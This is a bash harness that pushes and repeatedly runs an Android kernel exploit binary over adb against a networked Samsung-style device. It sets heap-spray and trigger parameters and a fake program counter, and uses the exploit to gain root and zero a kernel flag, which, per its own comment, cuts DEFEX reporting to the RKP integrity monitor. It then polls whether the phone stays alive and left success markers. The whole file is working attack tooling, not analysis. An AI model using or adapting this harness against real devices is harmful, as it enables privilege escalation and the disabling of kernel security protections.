#!/bin/bash
# 写 0 到 is_dsms_initialized_flag（.bss, 0xffffff800b4a9bc0）⇒ 切断 defex→RKP 报告
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.m4
OFFS=${OFFS:-0x3429BC0}
BASE="G12_TEXT_BASE=0xffffff8008080000 G12_STAMP_FX1=1 G12_FX1_TARGET_REL=$OFFS G12_FX1_VERIFY=1 G12_FX1_LK_OFF=0x50 G12_SPRAY_LOOP=3 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 40); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && return 0; sleep 6; done; return 1; }
for a in $(seq 1 ${N:-5}); do
  wait_up || { echo "[$a] no device"; break; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  timeout 150 $ADB shell "cd /data/local/tmp && $BASE timeout 40 ./glfZ root >/dev/null 2>&1; echo rc=\$?" 2>&1|tail -1
  U=""; M=""
  for w in $(seq 1 14); do
    adb connect 192.168.31.142:5555 >/dev/null 2>&1
    U=$(timeout 10 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
    M=$(timeout 15 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
    [ -n "$M" ] && [ -n "$U" ] && break
    sleep 7
  done
  echo "[$a] alive_up=$U  marks='$M'"
  case "$M" in *rq1*) [ -n "$U" ] && echo "[$a] *** rq1 + DEVICE ALIVE ***";; esac
done
